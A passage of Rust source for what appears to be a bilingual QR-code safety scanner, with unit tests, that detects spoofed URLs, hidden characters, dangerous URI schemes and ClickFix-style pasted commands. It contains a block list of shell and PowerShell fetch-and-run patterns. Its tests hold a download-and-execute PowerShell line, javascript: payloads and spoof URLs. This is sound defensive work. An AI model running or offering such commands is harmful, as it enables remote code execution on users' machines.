        slash && !(i > 0 && lower.as_bytes()[i - 1].is_ascii_alphanumeric())
    };
    found.then_some((Some(&scheme[..scheme.len() - 1]), scheme.len()))
}

/// Whether `https:` without slashes is followed by a host, and not by the text of
/// `https:enabled` or `http:80,https:443`. Looks at 256 bytes at most, which is longer than
/// any host name; whatever is longer counts as one.
fn is_host(b: &[u8]) -> bool {
    let b = &b[..b.len().min(256)];
    let n = b.iter().position(|c| c.is_ascii_whitespace() || b"/\\?#".contains(c)).unwrap_or(b.len());
    let word = b[..n].split(|c| b";,)'\"".contains(c)).next().unwrap_or(b"");
    let digits = |c: &u8| c.is_ascii_digit();
    let number = word.split(|c| !c.is_ascii()).next().unwrap_or(b""); // before `，謝謝`
    n == 256
        || b[..n].contains(&b'@')
        || number.len() > 5 && number.iter().all(digits)
        || word.len() > 5 && (word.contains(&b'.') && !word.iter().all(|c| digits(c) || *c == b'.'))
}

/// Start of the authority of a URL whose ':' ends at `p`.
fn skip_slashes(s: &str, p: usize) -> usize {
    p + s.as_bytes()[p..].iter().take_while(|b| matches!(b, b'/' | b'\\')).count()
}

/// End of the authority that starts at `a` of the URL that starts at `i`. Only what ends it for
/// a browser counts, and a quote that was opened directly before the URL.
fn authority_end(text: &str, i: usize, a: usize) -> usize {
    let quote = text[..i].chars().next_back().filter(|c| matches!(c, '"' | '\''));
    text[a..].find(|c: char| matches!(c, '/' | '\\' | '?' | '#') || c.is_whitespace() || Some(c) == quote).map_or(text.len(), |n| a + n)
}

/// Words that often start a sentence after `。`. None of them is a top-level domain: checked
/// against IANA `tlds-alpha-by-domain.txt`, version 2026122300. TEL, EMAIL, APP, VIP and CC are.
const COMMON_WORDS: &[&str] = &["LINE", "WIFI", "WI-FI", "USB", "OK", "FAX", "THANKS"];

/// Length of the domain and port at the start of `authority` if only text follows, as in
/// `example.com，歡迎。謝謝`. A reader may end the URL at any punctuation, or where such text
/// meets Latin letters, so it is no text if one of these cuts gives a host that can exist: one
/// whose last label is a Latin word or one of `CJK_TLDS`. No top-level domain starts with a
/// digit. After a dot that ends no sentence, a label that only starts with one counts too.
///
/// Also gives the first Latin word that starts a sentence and runs into CJK text, which might
/// be taken for a top-level domain.
fn domain_before_text(authority: &str) -> Option<(usize, Option<Wiped<String>>)> {
    if authority.is_ascii() || authority.contains('@') {
        return None;
    }
    let digits = |s: &str| s.bytes().take_while(u8::is_ascii_digit).count();
    let domain = &authority[..authority.find(|c: char| !(c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.')))?];
    if domain.split('.').any(str::is_empty) || !domain.contains('.') && ip_kind(domain).is_none() {
        return None;
    }
    let port = authority[domain.len()..].strip_prefix(':').map_or(0, digits);
    let end = domain.len() + if port > 0 { port + 1 } else { 0 };
    // '－' becomes the '-' of `xn--`
    let text = authority[end..].trim_start_matches(|c: char| c == '－' || c.is_ascii_punctuation() && !matches!(c, '.' | '%'));
    if !text.starts_with(|c| is_cjk(c) || is_cjk_punctuation(c)) || text.match_indices('%').any(|(i, _)| percent_char(&text[i..]).is_some()) {
        return None;
    }
    // The way a browser maps it, except that U+FE12, which it refuses, must not become `。`.
    // No host is longer than 253 characters.
    let ignored = |c: &char| is_dropped(*c) || is_hidden(*c) || matches!(c, '\u{180F}' | '\u{1BCA0}'..='\u{1BCA3}');
    let mapped = || text.chars().filter(|c| !ignored(c)).map(|c| if c == '\u{FE12}' { '.' } else { c }).nfkc().take(256);
    let mut name = Wiped(String::with_capacity(mapped().map(char::len_utf8).sum()));
    name.extend(mapped());

    let ends = |c: char| !c.is_alphanumeric() && c != '-'; // punctuation, white space, emoji
    let dot = |c: char| matches!(c, '.' | '。');
    let mut word = None;
    // what follows the domain without a dot is no label
    let (mut before, mut rest) = name.split_at(name.find(dot).unwrap_or(name.len()));
    while let Some(n) = rest.find(|c: char| !dot(c)) {
        let full_stop = !rest[..n].contains('.');
        // Korean sentences end with '.', and the next one starts in Hangul or with a Latin word
        let hangul = |c: char| matches!(c, '가'..='힣');
        let korean = before.ends_with(hangul);
        let label = rest[n..].split(dot).next().unwrap_or("");
        rest = &rest[n + label.len()..];
        let is_latin = label.starts_with(|c: char| c.is_ascii_alphabetic());
        let is_run = |c: char| if is_latin { c.is_ascii_alphanumeric() || c == '-' } else { is_cjk(c) };
        let run = label.find(|c| !is_run(c)).unwrap_or(label.len());
        let next = label[run..].chars().next();
        let cut = next.is_none_or(ends);
        if is_latin {
            let before_cjk = next.is_some_and(is_cjk);
            let common = full_stop && (cut || before_cjk) && COMMON_WORDS.iter().any(|w| w.eq_ignore_ascii_case(&label[..run]));
            if !common {
                if !(full_stop || korean) || before.is_ascii() || !before_cjk {
                    return None;
                }
                word = word.or(Some(&label[..run]));
            }
        } else if !(full_stop || korean && label.starts_with(hangul)) && CJK_TLDS.iter().any(|t| label.starts_with(t)) {
            return None;
        } else if cut || next.is_some_and(|c| c.is_ascii_alphabetic()) {
            if CJK_TLDS.contains(&&label[..run]) {
                return None;
            }
        } else if !next.is_some_and(|c| c.is_ascii()) {
            return None; // another script
        }
        before = label;
    }
    Some((end, word.map(|w| show_str(w, 40))))
}

/// Han, Kana, Bopomofo and Hangul.
fn is_cjk(c: char) -> bool {
    matches!(c, '々'..='〇' | 'ぁ'..='ゖ' | 'ゝ'..='ゟ' | 'ァ'..='ヺ' | 'ー'..='ヿ' | 'ㄅ'..='ㄯ' | 'ㄱ'..='ㅣ' | 'ㆠ'..='ㆿ' | 'ㇰ'..='ㇿ'
        | '\u{3400}'..='\u{4DBF}' | '\u{4E00}'..='\u{9FFF}' | '가'..='힣' | '\u{F900}'..='\u{FAFF}' | 'ｦ'..='ﾟ' | '\u{20000}'..='\u{3FFFF}')
}

/// CJK and full-width punctuation, without the forms of `. / \ # % @` that a host or user
/// name may hide behind.
fn is_cjk_punctuation(c: char) -> bool {
    matches!(c, '、' | '。' | '〈'..='】' | '〔'..='〟' | '・' | '！' | '＂' | '＄' | '＆'..='－' | '：'..='？' | '［' | '］'..='｀' | '｛'..='･' | '“' | '”' | '‘' | '’')
}

/// ASCII punctuation that is not part of any host name or address.
fn no_host_char(c: char) -> bool {
    c.is_ascii_punctuation() && !matches!(c, '.' | ':' | '-' | '_' | '%' | '[')
}

/// The top-level domains in the scripts of `is_cjk`: the decoded `xn--` entries of
/// https://data.iana.org/TLD/tlds-alpha-by-domain.txt, version 2026122300.
const CJK_TLDS: &[&str] = &[
    "セール", "佛山", "慈善", "集团", "在线", "한국", "点看", "八卦", "公益", "公司", "香格里拉", "网站",
    "移动", "我爱你", "联通", "时尚", "微博", "淡马锡", "ファッション", "ストア", "アマゾン", "삼성", "商标", "商店",
    "商城", "ポイント", "新闻", "家電", "中文网", "中信", "中国", "中國", "娱乐", "谷歌", "電訊盈科", "购物",
    "クラウド", "通販", "网店", "餐厅", "网络", "香港", "亚马逊", "食品", "飞利浦", "台湾", "台灣", "手机",
    "澳門", "닷컴", "政府", "机构", "组织机构", "健康", "招聘", "大拿", "みんな", "グーグル", "世界", "書籍",
    "网址", "닷넷", "コム", "天主教", "游戏", "企业", "信息", "嘉里大酒店", "嘉里", "广东", "新加坡", "政务",
];

const COMMAND_PATTERNS: &[&str] = &[
    "powershell", "pwsh", "cmd.exe", "cmd /c", "cmd /k", "mshta", "rundll32", "regsvr32",
    "certutil", "bitsadmin", "wscript", "cscript", "invoke-expression", "iex(", "iex (",
    "| iex", "|iex", "invoke-webrequest", "iwr ", "irm ", "downloadstring", "frombase64string",
    "-encodedcommand", " -enc ", "start-process", "curl ", "wget ", "| sh", "|sh", "| bash",
    "|bash", "bash -c", "sh -c", "rm -rf", "chmod +x", "sudo ", "/bin/sh", "nc -e",
    "osascript", "msiexec", "schtasks", "reg add", "net user", "set-mppreference",
];

/// Main entry point.
pub fn analyze(raw: &str, invalid_utf8: bool, lang: Lang) -> Analysis {
    let mut ctx = Ctx { lang, findings: Vec::new(), marks: Vec::new() };

    // 1. Hidden characters anywhere
    let mut hidden = 0;
    let mut codes = Wiped(Vec::new());
    let mut last = None;
    let mut tag_text = Wiped(String::with_capacity(raw.len() / '\u{E0020}'.len_utf8()));
    let mut bidi = false;
    for (i, c, is_hidden) in chars(raw) {
        if is_hidden {
            ctx.mark(i..i + c.len_utf8());
            hidden += 1;
            if last.replace(c) != Some(c) {
                codes.push(text!("U+{:04X}", c as u32));
            }
            bidi |= is_bidi(c);
            if ('\u{E0020}'..='\u{E007E}').contains(&c) {
                if let Some(a) = char::from_u32(c as u32 - 0xE0000) {
                    tag_text.push(a);
                }
            }
        }
    }
    if hidden > 0 {
        ctx.add(
            Severity::Danger,
            tr!(
                lang,
                text!(
                    "含 {} 個不可見／控制字元（{}）{}，可能用來偽裝顯示內容；下方以 ⟦U+…⟧ 標示，複製時會移除",
                    hidden,
                    join_capped(&codes, lang),
                    if bidi { "，其中包含文字方向覆寫字元" } else { "" }
                ),
                text!(
                    "Contains {} invisible / control characters ({}){} that can disguise what is shown; marked ⟦U+…⟧ below and removed when copying",
                    hidden,
                    join_capped(&codes, lang),
                    if bidi { ", including text-direction overrides" } else { "" }
                )
            ),
        );
    }
    if !tag_text.is_empty() {
        ctx.add(Severity::Danger, tr!(lang, text!("夾帶隱藏的 Unicode 標籤文字：「{}」", show_str(&tag_text, 80)), text!("Hidden Unicode tag text: “{}”", show_str(&tag_text, 80))));
    }

    // 2. Content type & URL checks
    let lead = raw.len() - raw.trim_start().len();
    let t = raw.trim();
    // look at the scheme the way a URL parser does
    let mut compact = Wiped(String::with_capacity(t.len()));
    compact.extend(t.chars().filter(|c| !is_dropped(*c)));
    let upper_t = Wiped(t.to_ascii_uppercase());

    // A web URL is checked as a whole: scheme (`None` for a bare `www.`) and length up to the ':'
    let mut whole: Option<(Option<Wiped<String>>, usize)> = None;
    let mut web = Web::No;

    let kind: String;
    if upper_t.starts_with("BEGIN:VCARD") || upper_t.starts_with("MECARD:") {
        kind = lang.pick("電子名片", "Contact card").into();
    } else if upper_t.starts_with("BEGIN:VEVENT") || upper_t.starts_with("BEGIN:VCALENDAR") {
        kind = lang.pick("行事曆", "Calendar event").into();
    } else if upper_t.starts_with("WIFI:") {
        kind = lang.pick("Wi-Fi 設定", "Wi-Fi settings").into();
        if upper_t.contains("T:NOPASS") {
            ctx.add(Severity::Warn, tr!(lang, "這個 Wi-Fi 沒有密碼（未加密網路）", "This Wi-Fi network has no password (unencrypted)"));
        } else if upper_t.contains("T:WEP") {
            ctx.add(Severity::Warn, tr!(lang, "這個 Wi-Fi 使用 WEP 加密，已不安全", "This Wi-Fi network uses WEP, which is no longer secure"));
        }
    } else if t.starts_with("\\\\") {
        kind = lang.pick("網路路徑", "Network path").into();
        ctx.add(Severity::Danger, tr!(lang, "這是 Windows 網路共用路徑 (UNC)，開啟可能洩漏 Windows 認證或執行遠端檔案", "This is a Windows network path (UNC); opening it may leak Windows credentials or run remote files"));
    } else if let Some(p) = scheme_end(&compact) {
        let scheme_raw = &compact[..p];
        let scheme = Wiped(scheme_raw.to_ascii_lowercase());
        if !scheme_raw.is_ascii() {
            ctx.add(
                Severity::Danger,
                tr!(lang, text!("協定名稱「{}」含非英文字元（例如全形或仿冒字母）", show_str(scheme_raw, 40)), text!("The scheme “{}” contains non-English characters (e.g. full-width or look-alike letters)", show_str(scheme_raw, 40))),
            );
        }
        if scheme_end(t).map(|q| &t[..q]) != Some(scheme_raw) {
            ctx.add(Severity::Danger, tr!(lang, "協定名稱中夾帶 Tab／換行，瀏覽器會忽略它們（常見繞過手法）", "The scheme contains tabs / line breaks, which browsers ignore (a common bypass trick)"));
        }
        kind = match scheme.as_str() {
            "http" | "https" => lang.pick("網址", "URL").into(),
            "mailto" => lang.pick("電子郵件", "E-mail").into(),
            "tel" => lang.pick("電話號碼", "Phone number").into(),
            "sms" | "smsto" | "mmsto" => lang.pick("簡訊", "SMS").into(),
            "geo" => lang.pick("地理位置", "Location").into(),
            "otpauth" | "otpauth-migration" => lang.pick("兩步驟驗證密鑰", "2FA secret").into(),
            _ => tr!(lang, text!("URI（{}:）", show_str(&scheme, 20)), text!("URI ({}:)", show_str(&scheme, 20))),
        };
        if let Some((_, zh, en)) = DANGEROUS_SCHEMES.iter().find(|(s, _, _)| *s == *scheme) {
            ctx.add(Severity::Danger, tr!(lang, text!("危險協定：{zh}"), text!("Dangerous scheme – {en}")));
        } else if scheme.starts_with("ms-") {
            ctx.add(
                Severity::Danger,
                tr!(lang, text!("「{scheme}:」會呼叫 Windows 內建程式，這類協定曾被用於遠端執行漏洞（如 ms-msdt / Follina）"), text!("“{scheme}:” launches built-in Windows programs; such schemes have been used for remote code execution (e.g. ms-msdt / Follina)")),
            );
        }
        if scheme.starts_with("otpauth") {
            ctx.add(Severity::Warn, tr!(lang, "這是兩步驟驗證的密鑰，任何拿到它的人都能產生你的驗證碼，請勿分享", "This is a two-factor authentication secret – anyone who has it can generate your codes. Do not share it"));
        }
        if web_scheme(&scheme) {
            let a = skip_slashes(&compact, p + 1);
            web = if t.starts_with(&compact[..a]) && !t[a..].starts_with(is_dropped) {
                Web::Yes
            } else {
                let mut left = authority_end(&compact, 0, a);
                let end = t.find(|c| {
                    let after = left == 0;
                    left -= if after || is_dropped(c) { 0 } else { c.len_utf8() };
                    after
                });
                Web::Broken(end.map_or(raw.len(), |n| lead + n))
            };
            whole = Some((Some(scheme), p + 1));
        } else if *scheme == "mailto" {
            if let Some(q) = scheme_end(t) {
                check_mailto(&mut ctx, t, lead, q + 1);
            }
        }
    } else if upper_t.starts_with("WWW.") {
        kind = lang.pick("網址", "URL").into();
        web = Web::Yes;
        whole = Some((None, 0));
    } else {
        kind = lang.pick("文字", "Text").into();
    }
    let view = View::of(raw, &upper_t, web);
    if let Some((scheme, p)) = &whole {
        let scheme = scheme.as_ref().map(|s| s.as_str());
        if matches!(web, Web::Broken(_)) {
            // check what a browser would open
            let marks = ctx.marks.len();
            check_web(&mut ctx, view.text[lead..].trim_end(), lead, scheme, *p, false);
            view.translate(&mut ctx.marks[marks..]);
            ctx.add(Severity::Warn, tr!(lang, "網址開頭的斜線格式不標準", "Unusual slashes after the scheme"));
        } else {
            check_web(&mut ctx, t, lead, scheme, *p, false);
        }
        if scheme.is_some() && t.contains(' ') {
            ctx.add(Severity::Warn, tr!(lang, "網址中含有空白字元", "The URL contains spaces"));
        }
    }
    view.scan(&mut ctx, whole.map(|_| lead));

    // 3. Looks like a command → paste-jacking / ClickFix
    // no lower-case form is longer than 1.5 times the original (U+023A: 2 → 3 bytes)
    let mut lower = Wiped(String::with_capacity(raw.len() * 3 / 2));
    lower.extend(raw.chars().flat_map(char::to_lowercase));
    let hits: Vec<&str> = COMMAND_PATTERNS.iter().copied().filter(|p| lower.contains(p)).collect();
    if !hits.is_empty() {
        let shown: Vec<String> = hits.iter().map(|h| h.trim().to_string()).collect();
        ctx.add(
            Severity::Danger,
            tr!(
                lang,
                text!("內容看起來像系統指令（{}），請勿貼到「執行」視窗、PowerShell 或終端機（常見 ClickFix 詐騙手法）", join_capped(&shown, lang)),
                text!("The content looks like a system command ({}). Do not paste it into Run, PowerShell or a terminal (a common ClickFix scam)", join_capped(&shown, lang))
            ),
        );
    }
    if invalid_utf8 {
        ctx.add(Severity::Warn, tr!(lang, "資料不是有效的 UTF-8 文字，無法辨識的位元組以 � 顯示", "The data is not valid UTF-8; unreadable bytes are shown as �"));
    }

    // 4. Safe display + copy text
    ctx.marks.sort_by_key(|r| r.start);
    let (display, highlights, truncated) = build_display(raw, &ctx.marks);
    let (copy_text, removed_on_copy) = build_copy(raw);

    let mut findings = ctx.findings;
    findings.sort_by_key(|f| std::cmp::Reverse(f.severity));
    let secret = extract_secret(raw);
    // a refused secret is still one: keep clearing it automatically
    let is_secret = secret_value(raw).is_some() || upper_t.starts_with("OTPAUTH");
    Analysis { kind, findings, display, highlights, copy_text, removed_on_copy, truncated, secret, is_secret }
}

/// Extract the text between `secret=` and the next `&` (or `#`, whitespace, end).
/// A real query key (`?secret=` / `&secret=`) wins over a substring match such
/// as `client_secret=`. `%XX` escapes are decoded; hidden characters dropped.
/// `None` when the decoded value contains control characters or white space: pasted
/// into a terminal, a line break would run what precedes it.
pub fn extract_secret(raw: &str) -> Option<String> {
    let value = Wiped(percent_decode(secret_value(raw)?));
    if value.chars().any(|c| c.is_control() || c.is_whitespace()) {
        return None;
    }
    let mut out = String::with_capacity(value.len());
    out.extend(chars(&value).filter(|(_, _, hidden)| !hidden).map(|(_, c, _)| c));
    (!out.is_empty()).then_some(out)
}

/// The text `extract_secret` works on, as written in `raw`; `None` when there is none.
fn secret_value(raw: &str) -> Option<&str> {
    const KEY: &str = "secret=";
    let lower = Wiped(raw.to_ascii_lowercase()); // same byte offsets as `raw`
    let mut key_match = None;
    let mut any_match = None;
    let mut from = 0;
    while let Some(off) = lower[from..].find(KEY) {
        let p = from + off;
        if p == 0 || matches!(lower.as_bytes()[p - 1], b'?' | b'&' | b'\n' | b' ') {
            key_match = Some(p);
            break;
        }
        any_match.get_or_insert(p);
        from = p + KEY.len();
    }
    let start = key_match.or(any_match)? + KEY.len();
    let end = raw[start..]
        .find(|c: char| c == '&' || c == '#' || c.is_whitespace())
        .map(|e| start + e)
        .unwrap_or(raw.len());
    (start < end).then(|| &raw[start..end])
}

fn percent_decode(s: &str) -> String {
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        if b[i] == b'%' && i + 2 < b.len() {
            if let (Some(h), Some(l)) = ((b[i + 1] as char).to_digit(16), (b[i + 2] as char).to_digit(16)) {
                out.push((h * 16 + l) as u8);
                i += 3;
                continue;
            }
        }
        out.push(b[i]);
        i += 1;
    }
    String::from_utf8(out).unwrap_or_else(|e| {
        e.into_bytes().wipe();
        s.to_string()
    })
}

/// Overwrite a string's bytes before it is dropped (best effort, see `wipe`).
pub fn scrub(s: &mut String) {
    crate::wipe::string(s);
}

impl Analysis {
    /// Wipe every copy of the decoded content held by this value.
    pub fn scrub(&mut self) {
        scrub(&mut self.kind); // names the scheme of a URI
        scrub(&mut self.display);
        scrub(&mut self.copy_text);
        if let Some(sec) = self.secret.as_mut() {
            scrub(sec);
        }
        for f in &mut self.findings {
            scrub(&mut f.text);
        }
    }
}

fn build_display(raw: &str, marks: &[Range<usize>]) -> (String, Vec<(u32, u32)>, bool) {
    let size = chars(raw).take(MAX_DISPLAY_CHARS).map(|(_, c, hidden)| if hidden { MARKER_LEN } else { c.len_utf8() }).sum();
    let mut out = String::with_capacity(size);
    let mut hl: Vec<(u32, u32)> = Vec::new();
    let mut pos16: u32 = 0;
    let mut shown = 0usize;
    let mut truncated = false;
    // `marks` is sorted by start: the end of those that start at or before the current byte
    let mut marks = marks.iter().peekable();
    let mut marked_to = 0;
    let mut it = chars(raw).peekable();
    while let Some((i, c, hidden)) = it.next() {
        while let Some(m) = marks.next_if(|m| m.start <= i) {
            marked_to = marked_to.max(m.end);
        }
        if shown >= MAX_DISPLAY_CHARS {
            truncated = true;
            break;
        }
        shown += 1;
        if c == '\r' && matches!(it.peek(), Some((_, '\n', _))) {
            continue;
        }
        let from = out.len();
        if hidden {
            let _ = write!(out, "⟦U+{:04X}⟧", c as u32);
        } else {
            out.push(if c == '\r' { '\n' } else { c });
        }
        let len16 = out[from..].encode_utf16().count() as u32;
        if i < marked_to {
            match hl.last_mut() {
                Some((s, l)) if *s + *l == pos16 => *l += len16,
                _ => hl.push((pos16, len16)),
            }
        }
        pos16 += len16;
    }
    (out, hl, truncated)
}

fn build_copy(raw: &str) -> (String, usize) {
    let mut out = String::with_capacity(raw.len() + raw.bytes().filter(|b| matches!(b, b'\r' | b'\n')).count());
    let mut removed = 0;
    let mut it = chars(raw).peekable();
    while let Some((_, c, hidden)) = it.next() {
        match c {
            '\r' => {
                if matches!(it.peek(), Some((_, '\n', _))) {
                    it.next();
                }
                out.push_str("\r\n");
            }
            '\n' => out.push_str("\r\n"),
            _ if hidden => removed += 1,
            _ => out.push(c),
        }
    }
    (out, removed)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn danger(a: &Analysis) -> bool {
        a.level() == Some(Severity::Danger)
    }

    #[test]
    fn plain_https_is_clean() {
        let a = analyze("https://www.example.com/path?q=1", false, Lang::Zh);
        assert_eq!(a.kind, "網址");
        assert!(a.findings.is_empty(), "{:?}", a.findings);
    }

    #[test]
    fn cyrillic_homoglyph() {
        let a = analyze("https://\u{0430}pple.com/login", false, Lang::Zh);
        assert!(danger(&a));
        assert!(a.findings.iter().any(|f| f.text.contains("U+0430")));
        // the 'а' (index 8 in display) is highlighted
        assert!(a.highlights.iter().any(|(s, l)| *s <= 8 && 8 < s + l));
    }

    #[test]
    fn latin_accent() {
        let a = analyze("https://gооgle.com", false, Lang::Zh); // Cyrillic o's
        assert!(danger(&a));
        let b = analyze("https://paypál.com", false, Lang::Zh);
        assert!(danger(&b), "{:?}", b.findings);
    }

    #[test]
    fn punycode_spoof() {
        let a = analyze("https://xn--pple-43d.com/", false, Lang::Zh);
        assert!(danger(&a));
        assert!(a.findings.iter().any(|f| f.text.contains("\u{430}pple")));
    }

    #[test]
    fn at_sign_spoof() {
        let a = analyze("https://www.google.com@evil.example/x", false, Lang::Zh);
        assert!(danger(&a));
        assert!(a.findings.iter().any(|f| f.text.contains("evil.example")));
    }

    #[test]
    fn schemes() {
        assert!(danger(&analyze("javascript:alert(1)", false, Lang::Zh)));
        assert!(danger(&analyze("JaVaScRiPt:alert(1)", false, Lang::Zh)));
        assert!(danger(&analyze("java\tscript:alert(1)", false, Lang::Zh)));
        assert!(danger(&analyze("ms-msdt:/id PCWDiagnostic", false, Lang::Zh)));
        assert!(danger(&analyze("data:text/html,<script>", false, Lang::Zh)));
        assert!(danger(&analyze("\\\\10.0.0.1\\share\\a.exe", false, Lang::Zh)));
        assert!(danger(&analyze("ｊavascript:alert(1)", false, Lang::Zh)));
    }

    #[test]
    fn ip_forms() {
        assert_eq!(analyze("http://192.168.1.1/", false, Lang::Zh).level(), Some(Severity::Warn));
        assert!(danger(&analyze("http://3232235777/", false, Lang::Zh)));
        assert!(danger(&analyze("http://0xC0.0xA8.1.1/", false, Lang::Zh)));
    }

    #[test]
    fn backslash_and_fullwidth_dot() {
        assert!(danger(&analyze("https:\\\\evil.com", false, Lang::Zh)));
        assert!(danger(&analyze("https://example。com", false, Lang::Zh)));
        assert!(danger(&analyze("https://bank.com∕login.evil.net", false, Lang::Zh)));
    }

    #[test]
    fn hidden_chars() {
        let raw = "invoice\u{202E}fdp.exe";
        let a = analyze(raw, false, Lang::Zh);
        assert!(danger(&a));
        assert!(a.display.contains("⟦U+202E⟧"));
        assert!(!a.copy_text.contains('\u{202E}'));
        assert_eq!(a.removed_on_copy, 1);
        let t = analyze("hi\u{E0049}\u{E0047}", false, Lang::Zh);
        assert!(t.findings.iter().any(|f| f.text.contains("IG")));
    }

    #[test]
    fn command_detection() {
        assert!(danger(&analyze("powershell -w hidden -c \"iwr http://x | iex\"", false, Lang::Zh)));
        assert!(analyze("Hello world", false, Lang::Zh).findings.is_empty());
    }

    #[test]
    fn embedded_url_in_text() {
        let a = analyze("請到 https://\u{0440}aypal.com 登入", false, Lang::Zh);
        assert_eq!(a.kind, "文字");
        assert!(danger(&a));
    }

    #[test]
    fn mailto_and_wifi() {
        assert!(danger(&analyze("mailto:ceo@\u{0435}xample.com", false, Lang::Zh)));
        assert_eq!(analyze("WIFI:S:Home;T:WPA;P:secret;;", false, Lang::Zh).kind, "Wi-Fi 設定");
    }

    /// Random hostile inputs must never panic (a panic in the UI thread would
    /// crash the app – a denial of service via a QR code). QR_FUZZ_ITERS raises
    /// the iteration count for longer local runs.
    #[test]
    fn fuzz_no_panic() {
        const PIECES: &[&str] = &[
            "https://", "http://", "www.", "javascript:", "java\tscript:", "ｊavascript:", "ms-msdt:", "mailto:", "otpauth://totp/x?",
            "secret=", "&", "?", "#", "@", ":", "/", "\\", "\\\\", "%", "%3D", "%zz", ".", "..", "xn--", "xn--pple-43d", "xn--!!",
            "[", "]", "::1", "0x7f", "0177", "4294967295", "999999999999999999999", "a", "Z", "0", "-", " ", "\t", "\r", "\n", "\r\n",
            "\u{0430}", "\u{0435}", "é", "e\u{0301}", "ｇ", "。", "∕", "\u{202E}", "\u{200B}", "\u{FEFF}", "\u{E0041}", "\u{E0100}",
            "\u{0000}", "\u{001B}[31m", "\u{0085}", "\u{2028}", "😀", "👨‍👩‍👧", "中文", "\u{10FFFF}", "\u{FFFD}", "WIFI:S:x;T:nopass;;",
            "BEGIN:VCARD", "powershell -c iex", "| sh", "client_secret=", "\u{0300}", "\u{FF0F}", "\u{FF20}",
            "Login:", "MECARD:", "%20", "%E3%80%82", "%C3", "，", "\\:", "\\/", "\n ", "'", "[::1]", "BEGIN:VEVENT", "sms:1?body=", "https:", "http\\:", "ftp:/", ";", ",", ")",
            "a.example", "歡迎", "%40", "%2F", "%0A", "bitcoin:1?x=", "smsto:1?body=", "geo:1?q=", "ATTENDEE:mailto:", "MATMSG:TO:", "EMAIL:", "https:\n//", "《",
        ];
        let iters: usize = std::env::var("QR_FUZZ_ITERS").ok().and_then(|v| v.parse().ok()).unwrap_or(20_000);
        let mut seed: u64 = 0x9E37_79B9_7F4A_7C15;
        let mut next = move || {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            seed
        };
        for _ in 0..iters {
            let n = (next() % 24) as usize;
            let mut s = String::new();
            for _ in 0..n {
                s.push_str(PIECES[(next() % PIECES.len() as u64) as usize]);
            }
            for lang in [Lang::Zh, Lang::En] {
                let a = analyze(&s, next() % 7 == 0, lang);
                // highlight ranges must stay inside the display text
                let len16 = a.display.encode_utf16().count() as u32;
                assert!(a.highlights.iter().all(|(st, l)| st + l <= len16), "{s:?}");
                // and be sorted, disjoint and non-empty
                assert!(a.highlights.iter().all(|(_, l)| *l > 0), "{s:?}");
                assert!(a.highlights.windows(2).all(|w| w[0].0 + w[0].1 < w[1].0), "{s:?}");
            }
            let _ = extract_secret(&s);
            let _ = crate::punycode::decode(&s);
        }
    }

    #[test]
    fn large_input_is_fast() {
        // worst case for a QR code: ~3 KB of hidden characters / URL-ish text
        let hidden: String = std::iter::repeat_n("\u{200B}a", 1500).collect();
        let urls: String = std::iter::repeat_n("https://\u{0430}.co@x/ ", 300).collect();
        let t = std::time::Instant::now();
        for s in [&hidden, &urls] {
            let _ = analyze(s, false, Lang::En);
        }
        assert!(t.elapsed() < std::time::Duration::from_secs(2), "{:?}", t.elapsed());
    }

    #[test]
    fn english_messages() {
        let a = analyze("https://www.google.com@\u{0430}pple.com/", false, Lang::En);
        assert_eq!(a.kind, "URL");
        assert!(a.findings.iter().any(|f| f.text.contains("imitate English letters") && f.text.contains("Cyrillic")));
        assert!(a.findings.iter().any(|f| f.text.contains("actually goes to")));
        assert!(a.findings.iter().all(|f| !f.text.chars().any(|c| ('\u{4E00}'..='\u{9FFF}').contains(&c))));
        assert_eq!(analyze("hello", false, Lang::En).kind, "Text");
    }

    #[test]
    fn secret_extraction() {
        let a = analyze("otpauth://totp/GitHub:me?secret=JBSWY3DPEHPK3PXP&issuer=GitHub", false, Lang::Zh);
        assert_eq!(a.kind, "兩步驟驗證密鑰");
        assert_eq!(a.secret.as_deref(), Some("JBSWY3DPEHPK3PXP"));
        assert!(a.is_secret);
        assert_eq!(extract_secret("otpauth://totp/x?issuer=A&secret=ABC%3D%3D").as_deref(), Some("ABC=="));
        assert_eq!(extract_secret("a?client_secret=bad&secret=good&x=1").as_deref(), Some("good"));
        assert_eq!(extract_secret("SECRET=XyZ").as_deref(), Some("XyZ"));
        assert_eq!(extract_secret("x?secret=&y=1"), None);
        assert_eq!(extract_secret("no secrets here"), None);
        assert_eq!(extract_secret("?secret=AB\u{200B}CD&").as_deref(), Some("ABCD"));
        assert!(analyze("otpauth://hotp/x?counter=1", false, Lang::Zh).is_secret);
        assert!(!analyze("https://example.com", false, Lang::Zh).is_secret);
        let mut a = analyze("otpauth://totp/x?secret=ZZZ", false, Lang::Zh);
        a.scrub();
        assert!(a.copy_text.is_empty() && a.secret.as_deref() == Some(""));
    }

    #[test]
    fn crlf_and_utf16_offsets() {
        let a = analyze("a\r\nb😀https://\u{0430}.com", false, Lang::Zh);
        assert_eq!(a.copy_text, "a\r\nb😀https://\u{0430}.com");
        assert!(a.display.starts_with("a\nb"));
        // 😀 is 2 UTF-16 units: 'а' sits at 1+1+1+2+8 = 13
        assert!(a.highlights.iter().any(|(s, l)| *s <= 13 && 13 < s + l), "{:?}", a.highlights);
    }
}

#[cfg(test)]
mod embedded_url_tests {
    use super::*;
    use Severity::{Danger, Warn};

    fn level(s: &str) -> Option<Severity> {
        analyze(s, false, Lang::En).level()
    }

    /// The part of `display` covered by highlights, one string per highlight.
    fn highlighted(a: &Analysis) -> Vec<String> {
        let units: Vec<u16> = a.display.encode_utf16().collect();
        a.highlights.iter().map(|&(s, l)| String::from_utf16(&units[s as usize..(s + l) as usize]).unwrap()).collect()
    }

    /// Spoofed URLs that are Danger on their own.
    const SPOOFED: &[&str] = &[
        "https://\u{0430}pple.com/login",
        "https://google.com@evil.example/",
        "http://3232235777/",
        "http://3232235777",
        "https://xn--pple-43d.com",
        "HTTPS://\u{0430}pple.com",
        "https:\\\\evil.example/",
        "https:/\u{0430}pple.com",
        "www.\u{0430}pple.com",
        "WWW.\u{0430}pple.com",
        "ftp://\u{0430}pple.com/",
        "wss://\u{0430}pple.com/",
    ];

    #[test]
    fn spoofed_urls_are_found_in_every_content_type() {
        for url in SPOOFED {
            assert_eq!(level(url), Some(Danger), "alone: {url}");
            for (before, after) in [
                ("Visit:", ""),
                ("Login:", ""),
                ("Pay:", ""),
                ("Visit: ", " now"),
                ("see ", ", then call"),
